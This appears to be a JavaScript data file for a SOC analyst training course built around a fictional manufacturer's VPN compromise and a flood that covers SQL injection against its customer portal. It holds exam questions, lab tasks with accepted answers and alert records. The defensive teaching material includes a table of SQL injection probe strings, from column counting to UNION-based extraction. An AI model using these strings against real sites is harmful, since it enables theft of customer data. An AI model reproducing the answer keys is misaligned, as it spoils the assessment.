        { q: 'IT applied the vendor mitigation to an exploited VPN appliance at 09:06. A manager asks if the incident can be closed. What is the BEST response?', options: ['Yes; the vulnerability is mitigated and the vendor confirms the fix blocks every known exploit path', 'Yes, once the appliance is rebooted to clear anything the attacker left running in memory', 'No; keep it open until the vendor ships a full patch to replace the temporary mitigation', 'No; patching closes the hole but leaves the attacker\'s account, files and stolen credentials'], answer: 3, explain: 'Patching stops new exploitation. Persistence and stolen credentials survive the patch, so the compromise must still be eradicated: remove the accounts, rebuild or restore the appliance, and reset every credential stored in its configuration.' },
        { q: 'An analyst must investigate a VPN appliance that cannot run an EDR agent. Which combination gives the BEST visibility?', options: ['Endpoint antivirus logs from the appliance and DHCP logs for the VPN address pool', 'The appliance\'s web, audit and session logs, network sensor data, and the vendor integrity checker', 'Only the firewall deny logs for the appliance, which show every connection the attacker attempted', 'Entra ID sign-in and audit logs, which record every VPN user who authenticated through single sign-on'], answer: 1, explain: 'For agentless edge devices, the device\'s own logs, network monitoring of its traffic and the vendor\'s file integrity tool are the main sources. Firewall denies show only what was blocked.' },
        { q: 'A local-realm VPN account created by the attacker on the appliance connected and received 10.60.9.14. What should the analyst examine NEXT to scope the intrusion?', options: ['All traffic and authentications from 10.60.9.14 during the session window', 'The email gateway, to find the phishing message that delivered the exploit', 'The CVSS vector for the flaw, to judge how far the attacker could reach', 'Customer portal logs, since attackers often pivot from VPN to web apps'], answer: 0, explain: 'The VPN pool address is the attacker\'s internal identity for that session. Everything it touched (firewall, DC logons, LDAP queries) during the session window defines the internal scope.' },
        { q: 'The attacker exported the appliance configuration, which stores the password for the LDAP bind account svc_vpnldap. After the appliance is contained, which action is MOST urgent?', options: ['Rename the appliance and change its management address so the attacker cannot reach it again', 'Lower the EPSS threshold for emergency patching so similar flaws are fixed sooner', 'Reset svc_vpnldap and every other secret in the configuration, then review where they were used', 'Disable LDAP on every domain controller until the svc_vpnldap bind account has been investigated'], answer: 2, explain: 'Any secret in an exported configuration must be treated as stolen. Resetting them and reviewing their use closes the attacker\'s path back in. Disabling LDAP would break the domain.' },
        { q: 'During an active VPN incident, an IDS alert shows an exploit attempt against the appliance from 10.20.5.40 with the payload echo vscan-7731. Which evidence BEST supports closing it as a benign true positive?', options: ['The source address is internal, so the request could not have come from the outside attacker in this incident', 'The appliance returned HTTP 200, showing the request was handled normally and nothing failed', 'The IDS assigned the alert Low severity, and no follow-on alerts fired from the appliance', 'Kestrel\'s scanner is the source, an approved change covers the window, and the payload is harmless'], answer: 3, explain: 'Source identity, authorization and a non-harmful payload together make it benign. Being internal proves nothing: today\'s attacker also had an internal address, 10.60.9.14.' },
        { q: 'The incident team must decide whether to take the VPN offline, which would disconnect plant engineers and outside OT vendors. What is the analyst\'s role in this decision?', options: ['Make the decision and shut the VPN down, since the analyst has the most current view of the attack', 'Give clear facts on attacker activity and risk so the incident commander, CIO and CISO can decide', 'Ask the plant managers to vote, since their engineers and vendors are the ones who lose access', 'Wait until the end of the shift so the decision can be handed to the incoming lead with full context'], answer: 1, explain: 'Containment that disrupts operations is a business decision. The analyst makes it possible by stating facts, such as an active attacker session and stolen credentials, with times and scope.' },
        { q: 'An emergency IDS rule written for the VPN vulnerability fires on a request to the public website: GET /products/search?q=pump%3Bseal+kit. The rule matches %3B anywhere in a URI. What is the BEST outcome?', options: ['False positive; scope the rule to the VPN appliance and the vulnerable API path', 'True positive; escalate as a second intrusion, since %3B is an encoded command separator', 'Benign true positive; the search really happened, so the rule needs no change', 'False negative; the rule missed the real exploit, which used a different encoding'], answer: 0, explain: 'A semicolon in a website search is not exploitation of the VPN, so the condition did not occur. Emergency rules are often broad by design; tightening the destination and path keeps them useful.' }
      ] },
      submit: {
        prompt: 'Write the 10:00 CDT shift-lead status update for the P1 that Dana Whitfield will forward to CISO Priya Natarajan. Use the status format from Monday. Include: a plain-language summary a non-technical executive understands; the attacker timeline in CDT from first exploit to end of the VPN session; what the attacker touched inside the network; what has been done (including the 09:06 mitigation) and why it is not enough; the decisions needed now, with your recommendation; and the time of the next update.',
        minWords: 200,
        rubric: [
          'Timeline is correctly converted to CDT (01:52 first exploit, 02:31 to 02:58 VPN session, scanning and LDAP queries in between)',
          'States what was touched (KST-DC-01 via svc_vpnldap, scan of 10.20.1.0/24) and what was not seen',
          'Explains clearly why the mitigation does not end the incident (rogue accounts, dropped file, stolen credentials)',
          'Names concrete decisions and a recommendation, such as isolating or rebuilding the appliance and resetting svc_vpnldap, with owners',
          'Readable by an executive: short, factual, no unexplained jargon'
        ]
      }
    },
    {
      n: 4,
      title: 'Shift 4: web attack',
      summary: 'SQL injection against the customer portal under cover of a traffic flood.',
      learn: { html: `
<p>The last shift of the week tests the habit that separates good SOC analysts from busy ones: when something loud happens, keep watching everything else. A traffic flood is noisy, visible and urgent, and it pulls every eye in the building toward it. That is exactly why attackers use floods as cover.</p>

<h4>Shift handoff from the night shift</h4>
<pre class="data">SHIFT HANDOFF   MDR night shift to Kestrel day shift   Thu 2027-04-15 07:00 CDT
Open incidents:     INC-2027-0414-01 (P1, KST-VPN-01) - appliance rebuilt on 9.4.3,
                    sgsupport and sgsupport-vpn removed, svc_vpnldap reset 16:10 Wed.
                    Tier 2 hunting for further use of the 3,214 LDAP results. No new activity.
                    PB07-0413 (restricted) - with HR and Legal.
Overnight:          Quiet. No P1/P2.
Expect today:       Customer portal order volume high (end of month shipping cutoff).
                    Web team ticket WEB-0302 (restore WAF SQLi rule group to Block) still open.
On call:            Tier 2 lead Marcus Chen; SOC manager Dana Whitfield;
                    web and cloud on-call Jordan Smith (adm_jsmith)</pre>

<h4>What is going on at Kestrel</h4>
<ul>
<li><strong>The customer portal</strong> <code>portal.kestrelmfg.example</code> runs in AWS (account 111122223333, us-east-2, VPC 10.100.0.0/16). Traffic flows from the internet to an Application Load Balancer (ALB) protected by an AWS WAF web ACL, then to Linux application servers, then to an Amazon RDS for PostgreSQL database. Customer uploads go to the S3 bucket <code>kestrel-portal-uploads</code>.</li>
<li><strong>What the portal holds:</strong> distributor and customer accounts (email, company, bcrypt password hash), order history, and API tokens that large customers use to pull order data into their own systems.</li>
<li><strong>WAF configuration:</strong> a rate-based rule blocks any single IP that sends too many requests; AWS managed rule groups cover common attacks and SQL injection. In February the SQL injection rule group was overridden to <em>Count</em> (log only) under exception EXC-0219 because it blocked legitimate order lookups. Ticket WEB-0302 to restore Block is still open.</li>
<li><strong>Log volume guard:</strong> to control cost, Kestrel's log pipeline drops WAF full logging to 1% sampling when volume spikes. Application logs and CloudWatch metrics are not sampled.</li>
</ul>
<p>An exception that turns a protection to log-only is a risk acceptance. Like any risk acceptance, it should have an owner and an end date. When you see one in a handoff, you know which door is open.</p>

<h4>Playbooks that apply today</h4>
<p><strong>PB-05 Denial of service.</strong> The web and cloud on-call owns mitigation: tightening rate rules, blocking sources, scaling. The SOC confirms the attack is real, tracks impact (error rate, latency) and keeps the incident ticket. One SOC rule matters most: <strong>during any denial-of-service event, one analyst watches everything that is not the flood.</strong> Today that is you.</p>
<p><strong>PB-06 Web application attack.</strong></p>
<ol>
<li><strong>Did it work?</strong> Status codes alone mislead. Look for database errors, changes in response size, and row counts in application logs.</li>
<li><strong>What was taken?</strong> Which tables, how many rows, which fields. Password hashes, tokens and personal data each trigger different follow-up.</li>
<li><strong>Contain:</strong> block the source, switch the WAF rule to Block, and if needed disable the vulnerable feature. Fixing the code (parameterized queries) is the real cure but takes longer.</li>
<li><strong>Rotate what was exposed:</strong> API tokens are usable immediately and must be revoked first. Password hashes require forced resets. Database credentials if the attacker could read them.</li>
<li><strong>Look for use:</strong> were stolen tokens or accounts used after the theft?</li>
<li><strong>Notify:</strong> customer personal data means the CISO, Legal and the privacy lead get involved for breach notification decisions. The SOC provides counts and times; it does not decide notification.</li>
</ol>
<p><strong>Severity.</strong> A flood that degrades the portal is P2 under the Kestrel standard. Confirmed theft of customer data is P1. When both happen at once, they are one incident at the higher severity, and the flood alerts are linked to it once the evidence ties them together.</p>

<h4>Communication expectations</h4>
<ul>
<li>Join the flood bridge, but report the SQL injection separately and loudly. "While we work the flood, the portal is also leaking data" is a sentence the bridge needs to hear the moment you can prove it.</li>
<li>Give exact numbers. "2,086 customer account records and 54 API tokens" lets Legal start work; "a lot of data" does not.</li>
<li>Never write a customer's name, an email address or a token value in a chat channel. Reference the record ID or customer number.</li>
</ul>

<h4>Technique refresher</h4>
<p><strong>Floods.</strong> T1498 Network Denial of Service covers floods that exhaust bandwidth. T1499.002 Service Exhaustion Flood covers floods aimed at an application service, such as an HTTP flood of expensive search requests. Random strings in a search parameter are a giveaway: each one misses every cache and forces real work on the server.</p>
<p><strong>SQL injection (T1190).</strong> When user input is pasted into a query string instead of passed as a parameter, an attacker can change the query. A manual attacker usually follows a recognizable progression, and every step leaves traces in the application and database logs:</p>
<table>
<tr><th>Step</th><th>Example input in an order parameter</th><th>What it tells the attacker</th></tr>
<tr><td>Break the syntax</td><td><code>KM-48812'</code></td><td>A database error (in PostgreSQL, "unterminated quoted string") means the input reaches the query unescaped.</td></tr>
<tr><td>Boolean test</td><td><code>KM-48812' AND '1'='1</code> then <code>'1'='2</code></td><td>Different results for true and false confirm control of the WHERE clause.</td></tr>
<tr><td>Count columns</td><td><code>' ORDER BY 5--</code>, <code>' ORDER BY 6--</code></td><td>The first number that errors is one more than the column count. A UNION must match it.</td></tr>
<tr><td>Fingerprint</td><td><code>' UNION SELECT NULL,version(),NULL...--</code></td><td>Database product and version.</td></tr>
<tr><td>Map the schema</td><td><code>... FROM information_schema.tables</code>, then <code>.columns</code></td><td>Table and column names.</td></tr>
<tr><td>Extract</td><td><code>... FROM some_table ORDER BY id LIMIT 500 OFFSET 0--</code></td><td>The data, often in pages to keep each response small.</td></tr>
</table>
<p>Time-based injection (for example PostgreSQL <code>pg_sleep</code>) shows up as slow responses rather than errors. Automated tools such as sqlmap send hundreds of requests quickly; a careful human may send a dozen, slowly, and stay under every rate limit. That is why a rate-based rule never fires on the most dangerous request of the day.</p>
<p><strong>WAF Count versus Block.</strong> In Count mode the WAF records that a rule matched but lets the request through. The WAF log will show the match under non-terminating rules while the final action is ALLOW. A Count match on a successful request is not "the WAF caught it"; it is the WAF watching it happen.</p>
<p><strong>Using what was stolen.</strong> API tokens are bearer credentials: whoever holds one is the customer, as far as the API knows. Using a stolen token is T1550.001 Use Alternate Authentication Material: Application Access Token. Look for each exposed token being used from a new IP address after the theft.</p>
<pre class="data">index=portal sourcetype=portal_app uri_path="/orders/track"
| stats count sum(bytes) AS bytes max(rows) AS max_rows values(status) AS statuses BY src_ip
| where max_rows&gt;1 OR mvcount(statuses)&gt;1
| sort - bytes</pre>
<p>A normal order lookup returns exactly one row. Any client that gets more than one row back, or a mix of 200 and 500 responses, deserves a look.</p>
<div class="callout"><strong>Analyst tip:</strong> Put the flood and the injection on one timeline. If the injection starts minutes after the flood and ends when it ends, you are looking at one operation, and the flood was the distraction.</div>
<div class="callout"><strong>Exam tip:</strong> CySA+ often asks for the BEST long-term fix for SQL injection. It is parameterized queries (prepared statements) with input validation. A WAF is a compensating control: valuable, but only when it is set to block.</div>
` },
      lab: {
        title: 'Shift 4 queue: 9 alerts, a flood and what it hid',
        intro: `<p>Thursday 2027-04-15, day shift. The queue holds 9 alerts (KST-14030 to KST-14038). The evidence is in two tools:</p>
<ul>
<li><strong>Kestrel Search:</strong> the per-minute load balancer and WAF metrics (<code>index=aws sourcetype=aws:cloudwatch</code>), the WAF log stream that keeps every managed-rule match even when full logging is sampled (<code>index=aws sourcetype=aws:waf</code>), and the portal application log for the order and API endpoints, 05:00 to 21:00 UTC (<code>index=portal sourcetype=portal_app</code>, parameters URL-decoded).</li>
<li><strong>Kestrel Packet Analyzer:</strong> a VPC mirror capture of the order tier from 13:05 to 13:46 CDT.</li>
</ul>
<p>All four sources are in <strong>UTC</strong>; the console is in CDT (UTC-5).</p>`,
        steps: [
          { text: 'Read the handoff and PB-06, then skim all 9 alerts in the w14-shift4 queue and put the flood and everything else on one timeline before triaging.', min: 4 },
          { text: 'In Kestrel Search, chart the CloudWatch metrics to time the flood, then find who the WAF SQL injection rules matched and what the WAF did with those requests (tasks 1 to 3).', min: 10 },
          { text: 'Run the row-count search from the briefing on the application log, then read the attacker\'s requests in order: probing, column count, schema, extraction (tasks 4 to 6).', min: 14 },
          { text: 'Open the capture in Kestrel Packet Analyzer. Read the headers of one request, then filter for the attacker\'s requests, follow the streams and read the responses (tasks 7 and 8).', min: 10 },
          { text: 'Triage all 9 alerts in the SOC Console. For each alert, say in your note whether it is the flood, the injection, the use of stolen data, or unrelated, and which tool evidence decided it.', min: 29 },
          { text: 'As shift lead, answer task 9.', min: 2 }
        ],
        console: 'w14-shift4',
        tools: [
          { id: 'packets', scenario: 'w14-shift4-portal', label: 'Open the order-tier capture in Kestrel Packet Analyzer' }
        ],
        search: { datasets: ['w14-kst-portal-cloudwatch-2027-04-15', 'w14-kst-portal-waf-2027-04-15', 'w14-kst-portal-app-2027-04-15'], query: 'index=aws sourcetype=aws:cloudwatch | timechart span=1m max(RequestCount) AS requests max(HTTPCode_ELB_5XX_Count) AS errors_5xx', earliest: '04/15/2027:00:00:00', latest: '04/16/2027:00:00:00' },
        tasks: [
          { q: 'Kestrel Search: from the CloudWatch metrics, at what time (CDT) did the flood start? (HH:MM)', accept: ['13:00', '1:00 pm', '01:00 pm', '13:00 cdt', '1:00pm', '13:00:00'], hint: 'Chart RequestCount per minute. Normal portal traffic runs near 1,000 a minute all day, so look for the minute where it jumps by two orders of magnitude, for example the earliest _time with RequestCount>10000.', explain: 'RequestCount goes from about 900 a minute to over 176,000 a minute at 18:00 UTC, which is 13:00 CDT, and falls back after 18:41 UTC (13:41 CDT). The 5XX count and p95 latency rise with it.' },
          { q: 'How many minutes after the flood began did the first injection request arrive?', accept: ['6', 'six', '6 minutes', '6 min'], hint: 'Compare the flood start with the first request from the SQL injection source in the application log.', explain: 'The flood began at 18:00:00 UTC and the first injection (a lone quote causing a database error) arrived at 18:06:12 UTC: 6 minutes. The last injection at 18:40:52 is 38 seconds before the flood stopped. One operation.' },
          { q: 'Kestrel Search: how many requests from 203.0.113.91 did the WAF SQL injection rule group match during the day?', accept: ['11', 'eleven'], hint: 'index=aws sourcetype=aws:waf httpRequest.clientIp=203.0.113.91 | stats count by action, nonTerminatingMatchingRules{}.action', explain: '11 matches, every one with nonTerminatingMatchingRules{}.action COUNT and a final action of ALLOW. Only the opening lone quote did not match. KST-14031 saw 5 of them because it fired at 13:20 CDT. The other 18 Count matches that day are customers with apostrophes in company names, the false positives behind EXC-0219.' },
          { q: 'How many columns does the vulnerable query return?', accept: ['5', 'five'], hint: 'Compare the ORDER BY 5 and ORDER BY 6 requests in the application log.', explain: 'ORDER BY 5 succeeded and ORDER BY 6 failed with "ORDER BY position 6 is not in select list", so the query has 5 columns. Every UNION that follows uses exactly 5 values.' },
          { q: 'Kestrel Search: how many portal_users rows were extracted in total?', accept: ['1412', '1,412'], hint: 'Sum the rows field for the attacker\'s requests whose order parameter reads FROM portal_users.', explain: '500 + 500 + 412 = 1,412 rows of id, email, bcrypt hash and company. The third page returned fewer than 500 rows, which means the table had been read to the end.' },
          { q: 'Kestrel Search: how many API tokens were extracted?', accept: ['37', 'thirty-seven', 'thirty seven'], hint: 'The rows field of the request that reads FROM api_tokens.', explain: 'The api_tokens UNION at 18:40:52 UTC returned 37 rows: 37 customer_id and token pairs. Tokens are usable immediately, so they are revoked first. The export at 18:52:07 UTC (KST-14034) shows one of them already in use.' },
          { q: 'Packet Analyzer: the TCP source of every request is the load balancer. Which HTTP header carries the real client address?', accept: ['X-Forwarded-For', 'x-forwarded-for', 'xff'], hint: 'Select any GET request and read every header in the details pane.', explain: 'X-Forwarded-For. Behind a load balancer the application tier only sees the balancer\'s address at the TCP layer, the same way the edge sensor only saw the proxy on Monday. The header, or a log that records it, ties the request to 203.0.113.91.' },
          { q: 'Packet Analyzer: what database product and version did the attacker\'s fingerprint request reveal?', accept: ['PostgreSQL 15.4', 'postgresql 15.4', 'postgres 15.4', '15.4', 'PostgreSQL 15.4 on x86_64-pc-linux-gnu'], hint: 'Filter http.request.uri contains "version" and follow the stream to the response.', explain: 'The UNION SELECT NULL,version(),... response carries "PostgreSQL 15.4 on x86_64-pc-linux-gnu" in the order_no field. The application log only records the row count; the capture shows what the attacker actually read. The same capture lists all 64 table names returned at 13:21 CDT.' },
          { q: 'How many of the 9 alerts in the queue belong to the incident, including the flood?', accept: ['5', 'five'], hint: 'Flood, injection, data volume and token reuse. Exclude other targets, approved changes and analyst activity.', explain: 'KST-14030 (flood), 14031 (WAF Count matches), 14032 (database errors), 14033 (response volume) and 14034 (stolen token use). 14035 targets a different server from a different IP, 14036 is the approved WAF change, 14037 is a Tier 2 analyst researching the attack, and 14038 is a geolocation error.' }
        ]
      },
      check: { title: 'Week 14 exam', questions: [
        { q: 'A flood degrades the customer portal. Six minutes after it starts, a single IP begins sending a dozen slow requests with SQL syntax to an order-lookup page. What should the SOC analyst assigned to "everything else" do FIRST?', options: ['Wait until the flood is resolved, since the bridge needs every analyst on the outage', 'Report it to the bridge as a separate, possibly related threat and start PB-06 scoping', 'Add the IP to the flood block list and close the alert, since the requests were few', 'Restart the application servers to clear any injected queries from the connection pool'], answer: 1, explain: 'Floods are common cover. The injection must be raised immediately and scoped as its own threat. Silently blocking the IP leaves the question of what was already taken unanswered.' },
        { q: 'A WAF log entry shows a SQL injection rule in nonTerminatingMatchingRules with action COUNT, and the request\'s final action is ALLOW. What does this mean?', options: ['The WAF blocked the request, because a matching SQL injection rule always terminates', 'The request was malformed, so the WAF could not evaluate it and passed it through', 'The rule matched but was set to log only, so the request reached the application', 'The rate-based rule took precedence and allowed the request below its threshold'], answer: 2, explain: 'Count records a match without blocking. The final ALLOW shows the request went through to the application.' },
        { q: 'Application logs show a request with ORDER BY 5-- succeeding and ORDER BY 6-- failing with a database error. What has the attacker learned?', options: ['The database version, which tells the attacker which payloads will work', 'The table names in the schema, sorted alphabetically', 'The password hash format stored in the users table', 'The number of columns in the query, needed for a UNION'], answer: 3, explain: 'Ordering by a column position that does not exist errors out. The highest working position gives the column count, which every UNION SELECT must match.' },
        { q: 'What is the BEST long-term fix for SQL injection in the order-lookup feature?', options: ['Parameterized queries (prepared statements) with input validation', 'A stronger WAF rule set in Block mode for the order-lookup path', 'Rate limiting the endpoint so automated injection tools are slowed', 'Encrypting the database at rest so stolen rows cannot be read'], answer: 0, explain: 'Parameterized queries keep input as data, never as SQL. The WAF is a compensating control; rate limits do not stop slow attacks; encryption at rest does nothing against queries the application runs.' },
        { q: 'An attacker extracted 37 API tokens and 1,412 bcrypt password hashes from a portal. Which action should happen FIRST?', options: ['Force a password reset for all 1,412 accounts', 'Revoke the 37 API tokens', 'Email all customers', 'Rebuild the database server'], answer: 1, explain: 'Bearer tokens work immediately for whoever holds them; bcrypt hashes must be cracked first. Revoke the tokens, then force resets, then notification decisions follow.' },
        { q: 'An HTTP flood sends random strings in a search parameter so every request misses the cache. Which ATT&CK technique fits BEST?', options: ['T1498 Network Denial of Service', 'T1190 Exploit Public-Facing Application', 'T1499.002 Service Exhaustion Flood', 'T1595.002 Vulnerability Scanning'], answer: 2, explain: 'The flood targets the application\'s work, not the network\'s bandwidth: Endpoint Denial of Service, Service Exhaustion Flood. T1498 is the tempting answer, but it describes floods that exhaust network bandwidth rather than a specific service.' },
        { q: 'A departing engineer\'s account copied 1,146 files from a share into a local folder, archived them with -p -mhe=on, deleted the folder and uploaded the volumes to a personal cloud account. Which artifact BEST answers "how many files left"?', options: ['The CASB upload log listing each archive volume sent to the personal account', 'The archive file names and volume sizes recorded in the EDR process events', 'The DLP label count from the alert that fired on the first upload', 'File server access events or the copy command that filled the staging folder'], answer: 3, explain: 'Header encryption hides the contents of the archive. The files that went into it are recorded where they were collected: 5145 events on the file server and the robocopy command line.' },
        { q: 'During an insider investigation, a Tier 1 analyst wants to ask the user\'s manager whether the late-night downloads were approved. What is the BEST guidance?', options: ['Do not contact the manager; send questions through the restricted case to Tier 2, HR and Legal', 'Ask the manager in person rather than by email, so there is no written record of the allegation', 'Ask the user directly, since it is faster and gives them a chance to explain the downloads', 'Post the question in the engineering team channel so the right approver can answer it quickly'], answer: 0, explain: 'Any contact outside the restricted case risks tipping off the subject and spreading an unproven allegation. Questions go through the case team.' },
        { q: 'A KEV-listed flaw affects Kestrel\'s VPN appliance. The patch is scheduled for tomorrow morning to avoid disrupting plant users. What should the SOC do TODAY?', options: ['Nothing yet; the change window is set, and hunting before the patch would duplicate work', 'Raise the CVSS score in the scanner so the patch is prioritized ahead of other changes', 'Hunt the appliance logs, network data and integrity checker for signs of exploitation', 'Disable verbose logging on the appliance so it has headroom to absorb an exploit attempt'], answer: 2, explain: 'KEV means exploitation is already happening elsewhere. Hunting in parallel with mitigation is how you find out whether the gap was used. Waiting for the patch assumes nobody got in first.' },
        { q: 'An appliance audit log shows admin.create user=sgsupport actor=system src=127.0.0.1 session=none. What is the MOST likely explanation?', options: ['An administrator created the account from the local console during a maintenance window', 'The vendor created a support account automatically during a firmware update', 'A scheduled job rotated the password of an existing service account', 'Code running on the appliance created the account, for example after exploitation'], answer: 3, explain: 'Accounts created by "system" from localhost with no admin session come from processes on the device itself. With an exploited flaw and an unapproved account name, attacker persistence is the likely cause.' },
        { q: 'A beacon analytic fires for a workstation behind an explicit proxy. The Zeek sensor at the edge shows only the proxy as the source. Which log BEST ties the beacon to a user?', options: ['Firewall logs, which record the NAT translation for each outbound session', 'Web proxy logs, which record the internal source IP and authenticated user', 'DHCP logs, which map the workstation\'s IP address to its hostname and MAC', 'Entra ID sign-in logs, which record the user signed in on each device'], answer: 1, explain: 'The proxy is the only device that sees both the workstation and the destination, and it usually records the authenticated user. DHCP maps IP to host but cannot see the beacon.' },
        { q: 'An analyst sees an "unfamiliar sign-in" alert. The user is at an approved trade show, using their compliant laptop, and passed number-matching MFA. What is the BEST disposition?', options: ['Benign true positive', 'False positive', 'Malicious true positive', 'False negative'], answer: 0, explain: 'The sign-in really was from an unfamiliar place, so the detection was correct, and the activity is authorized. A false positive would mean the condition never happened, such as a geolocation error.' },
        { q: 'Several sign-ins from Plant 2\'s known egress IP suddenly geolocate to another country, the same day the IP intelligence provider updated its database. No other signs of compromise exist. What is the disposition and fix?', options: ['True positive; reset all Plant 2 passwords and revoke active sessions', 'Benign true positive; no change, since the sign-ins were from employees', 'False positive; add the Plant 2 egress IP to a trusted named location', 'False negative; add detections for sign-ins from impossible locations'], answer: 2, explain: 'Nobody travelled; the geolocation data was wrong, so the condition did not happen. Defining the known egress as a named location stops the rule from depending on third-party geolocation for Kestrel\'s own sites.' },
        { q: 'Which statement BEST describes how alerts should relate to tickets during a multi-alert incident at Kestrel?', options: ['Each alert becomes its own incident so every detection keeps a separate owner, timeline and severity rating', 'Only the first alert is ticketed; the rest are deleted to keep the queue and metrics clean', 'The highest-severity alert is kept as the incident record, and the others are closed as false positives', 'The first confirmed alert is the parent; related alerts are triaged on their evidence and linked as children'], answer: 3, explain: 'Parent and child linking keeps one incident record with complete evidence. Deleting or mislabeling related alerts loses scope and distorts metrics.' },
        { q: 'A night-shift analyst rated "VPN appliance downloaded an ELF file over HTTP from a bare IP" as Low, "possible vendor update". What was the main triage error?', options: ['Not checking the appliance\'s baseline and the open KEV entry before deciding', 'Not escalating straight to the CIO, since the device sits on the network perimeter', 'Using the wrong ATT&CK technique, which led to the wrong playbook and severity', 'Not running a CVSS calculator to score the downloaded file before rating it'], answer: 0, explain: 'The appliance never initiates such connections, and its vulnerability had just been published as exploited. Comparing with baseline and current context would have revealed the intrusion hours earlier.' },
        { q: 'Which line BEST belongs in a shift-lead report to the SOC manager after a P1 web attack?', options: ['The portal was hacked badly and a lot of customer data is out; the team is working on it and will update when we know more', 'Customer emails affected: (pasted list of the 1,412 addresses from portal_users so the manager can review them)', '203.0.113.91 extracted 1,412 portal_users rows and 37 API tokens, 13:29-13:41 CDT; tokens revoked 14:20; one was used at 13:52', 'The web team should have fixed the WAF months ago; this breach traces straight back to their open ticket from February'], answer: 2, explain: 'Reports need precise, time-stamped facts and actions. Pasting personal data spreads the breach, vague language helps no one decide, and blame belongs in a lessons-learned review, not a status line.' },
        { q: 'Under NIST SP 800-61 Rev. 3, incident response recommendations are organized around which structure?', options: ['The seven Cyber Kill Chain stages', 'The NIST Cybersecurity Framework 2.0 Functions', 'The four phases of the original 2012 lifecycle only', 'The 15 ATT&CK tactics'], answer: 1, explain: 'Rev. 3 (2025) aligns incident response with CSF 2.0 Functions: Govern, Identify, Protect, Detect, Respond and Recover. The older Rev. 2 lifecycle (preparation; detection and analysis; containment, eradication and recovery; post-incident activity) still appears in many questions.' },
        { q: 'A WAF rule group was set to Count in February because of false positives, and a ticket to restore Block stayed open for two months. In risk terms, what was this exception?', options: ['Risk acceptance, which needed an owner, compensating controls and an expiry date', 'Risk transference, since the WAF vendor carries the risk while the rule is in Count', 'Risk avoidance, because the false positives that blocked customers were eliminated', 'A false negative, because the rule group saw attacks but did not report them'], answer: 0, explain: 'Leaving a control in log-only mode accepts the risk it was meant to reduce. Exceptions need an owner, an end date and, ideally, a narrower scope or compensating control.' },
        { q: 'An analyst finds a Tier 2 colleague\'s workstation browsing sqlmap documentation during the web incident, flagged by the proxy as "hacking tools". What is the BEST disposition?', options: ['True positive; escalate as an insider threat, since sqlmap is an attack tool', 'Benign true positive, P4; it is authorized research tied to the incident', 'False positive; delete the alert, since the proxy category is often wrong', 'True positive, P1; hacking tools on an analyst host during a breach is critical'], answer: 1, explain: 'The browsing really happened and matches the category, and it is authorized work tied to the incident. Benign true positive with a note.' },
        { q: 'Eleven minutes after an API token table was dumped, a customer token is used from the attacker\'s IP to export 2,914 orders. Which ATT&CK technique BEST fits the token use?', options: ['T1190 Exploit Public-Facing Application', 'T1134.001 Access Token Manipulation: Token Impersonation/Theft', 'T1528 Steal Application Access Token', 'T1550.001 Use Alternate Authentication Material: Application Access Token'], answer: 3, explain: 'Using a stolen token to authenticate is T1550.001. T1528 covers stealing a token (here the theft happened through SQL injection, T1190); T1134.001 is about Windows access tokens on a host, not application tokens.' }
      ] },
      submit: {
        prompt: 'Portfolio piece: Best tickets + shift-lead report. Part 1: choose your two best tickets from this week\'s four shifts and rewrite them to the Kestrel standard (summary, disposition and severity with reason, affected assets and users, evidence with alert IDs, timeline with time zone, ATT&CK mapping, actions, recommendation). Part 2: write the Thursday shift-lead report for Dana Whitfield covering the flood and the SQL injection as one incident: what happened in order (CDT), what was taken (exact counts), what was used, what has been contained, what is still open (token revocation, password resets, WAF exception, code fix), who owns each item, and one detection or process improvement from the week.',
        minWords: 300,
        portfolio: true,
        rubric: [
          'Two tickets are complete, evidence-backed and correctly classified, with alert IDs and times in a stated zone',
          'The shift-lead report links the flood and the injection with timeline evidence (6 minutes after start, ending as the flood ended)',
          'Scope is exact: 1,412 portal_users rows, 37 API tokens, one token used for C-10442 to export 2,914 orders',
          'Open items have owners and follow the right order (revoke tokens first, then resets, then restore WAF Block and fix the query)',
          'Proposes one specific improvement, such as expiring risk exceptions or a row-count analytic on lookup endpoints'
        ]
      }
    }
  ]
});

window.SOC_addAlerts([
  { id: 'w14-shift1', week: 14, title: 'Week 14 Shift 1: phishing wave', note: 'Monday 2027-04-12 day shift. Times are CDT (UTC-5). One incident is hidden in the queue.' }
], [
{
  id: 'KST-14001', set: 'w14-shift1', time: '2027-04-12 08:22 CDT', source: 'Email security gateway', toolSeverity: 'Medium',
  title: 'Campaign detected: 23 messages from a first-time sender with a rewritten link',
  context: [['Sender', 'notices@fedfreight-notices.example ("FedFreight Notices"), first seen today'], ['Recipients', '23 users: Finance 9, Purchasing 8, Plant 1 shipping 6'], ['Asset criticality', 'Mixed; includes Finance accounts payable']],
  evidence: `Subject:    Freight delivery exception - BOL 44721 - action required
Delivered:  08:02 to 08:09 CDT, 23 of 23 delivered (no attachment)
Link:       hxxps://fedfreight-notices[.]example/doc/view?id=44721  (rewritten by URL protection)
SPF: pass   DKIM: pass (d=fedfreight-notices.example)   DMARC: none published
Domain age: 3 days
Retro-scan 08:20: link now serves BOL_44721.zip containing BOL_44721.js`,
  pivots: [['URL click tracking', '4 recipients clicked: pgibson 08:31, rwhite 08:47, jcarter 08:52, dfrye 09:01 (CDT).'], ['Web proxy', 'pgibson\'s download of BOL_44721.zip was allowed at 08:31. The domain was recategorized as newly registered at 08:44, so the three later clicks were blocked.'], ['EDR', 'KST-FIN-WS-022 (pgibson) has had open High alerts since 08:33.']],
  links: [{ label: 'Read the headers in Kestrel Header Analyzer', tool: 'mailhdr', scenario: 'w14-shift1-fedfreight' }, { label: 'Search the proxy for the lure domain', tool: 'search', q: 'index=proxy dest_host="fedfreight-notices.example" | table _time, src_ip, user, method, url, status, action', datasets: ['w14-kst-proxy-2027-04-12'] }],
  answer: { disposition: 'tp', severity: 'P2', techniques: ['T1566.002', 'T1204.001', 'T1566'], escalate: true },
  explain: 'A three-day-old domain, a freight lure timed to quarter close, and a link that now serves a ZIP with a JavaScript file: this is phishing (T1566.002). Passing SPF and DKIM only proves the attacker owns fedfreight-notices.example. On its own a delivered-but-unclicked campaign would be P3 for Tier 1, but the pivots show one allowed download followed by EDR alerts on pgibson\'s host. This campaign is the delivery step of a confirmed malware infection, so it becomes the parent ticket at P2 and goes to Tier 2.'
},
{
  id: 'KST-14002', set: 'w14-shift1', time: '2027-04-12 08:51 CDT', source: 'User-reported phishing', toolSeverity: 'Medium',
  title: 'User reported "Freight delivery exception" email',
  context: [['Reporter', 'dlang (Finance, accounts payable)'], ['Host', 'KST-FIN-WS-014'], ['Asset criticality', 'High (finance workstation)']],
  evidence: `Reported via Report Phishing button at 08:49 CDT
